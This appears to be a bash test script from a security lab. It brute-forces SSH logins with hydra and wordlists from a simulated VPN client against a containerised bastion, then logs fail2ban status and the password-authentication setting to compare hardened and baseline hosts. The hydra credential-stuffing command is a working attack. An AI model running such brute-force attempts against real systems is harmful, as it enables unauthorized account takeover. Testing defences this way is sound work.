#!/usr/bin/env bash
# Independent scenario C — credential stuffing from an ALREADY-ALLOWED
# network position (persona: vpn-client-sim, i.e. "attacker stole/guessed
# a VPN credential" — a standard assume-breach premise). This is
# deliberately different from the kill chain's step 4 (which attacks from
# the *external*, not-yet-authorized attacker position and is answered by
# network segmentation alone): here, network segmentation is NOT the
# control being tested — the source is on net-vpn, which
# firewall/nftables/ruleset.nft allows through to admin-bastion:22 in
# every topology that has that rule at all. What differs between T2 and T3
# is entirely host-layer: T2's admin-bastion image has fail2ban installed
# but never started (baseline), and PasswordAuthentication yes with a
# guessable password; T3's has had ansible/roles/bastion_hardening applied
# (fail2ban tuned + running, PasswordAuthentication no entirely). See
# results/ for which of those two independent controls ends up mattering
# in each topology.
#
# Usage: ./scenario_bruteforce_fail2ban.sh <t1|t2|t3>
set -uo pipefail
cd "$(dirname "${BASH_SOURCE[0]}")"
source lib/common.sh "$@"

DIR="$(ensure_evidence_dir scenario_bruteforce_fail2ban)"
RUN_LOG="$DIR/run.log"
: > "$RUN_LOG"

echo "VPN-position credential-stuffing scenario against T=$TOPO ($TOPO_NAME) — $(date -u +%Y-%m-%dT%H:%M:%SZ)" | tee -a "$RUN_LOG"

if docker exec "$ADMIN_BASTION" fail2ban-client status sshd >/dev/null 2>&1; then
    echo "\$ fail2ban sshd jail status BEFORE:" | tee -a "$RUN_LOG"
    docker exec "$ADMIN_BASTION" fail2ban-client status sshd 2>&1 | tee -a "$RUN_LOG"
else
    echo "fail2ban sshd jail: not active on this host (expected on T1/T2 baseline — only T3's Ansible run starts+tunes it)" | tee -a "$RUN_LOG"
fi

docker cp wordlists/admin_users.txt "$VPN_CLIENT":/tmp/admin_users.txt
docker cp wordlists/admin_passwords.txt "$VPN_CLIENT":/tmp/admin_passwords.txt
echo | tee -a "$RUN_LOG"
echo "\$ hydra -L admin_users.txt -P admin_passwords.txt -t 1 ssh://172.20.3.10 (from vpn-client-sim, -t 1 = sequential, so fail2ban's findtime window has a fair chance to matter; 90s bound)" | tee -a "$RUN_LOG"
docker exec "$VPN_CLIENT" timeout 90 hydra -L /tmp/admin_users.txt -P /tmp/admin_passwords.txt -t 1 -f ssh://172.20.3.10 2>&1 | tee -a "$RUN_LOG" || true

echo | tee -a "$RUN_LOG"
if docker exec "$ADMIN_BASTION" fail2ban-client status sshd >/dev/null 2>&1; then
    echo "\$ fail2ban sshd jail status AFTER:" | tee -a "$RUN_LOG"
    docker exec "$ADMIN_BASTION" fail2ban-client status sshd 2>&1 | tee -a "$RUN_LOG"
fi

echo "\$ effective PasswordAuthentication setting on admin-bastion (0=inherits/absent means default 'yes' — see docker/admin-bastion/sshd_config.baseline):" | tee -a "$RUN_LOG"
docker exec "$ADMIN_BASTION" sshd -T 2>&1 | grep -i passwordauthentication | tee -a "$RUN_LOG"

echo "Evidence written to: $DIR"
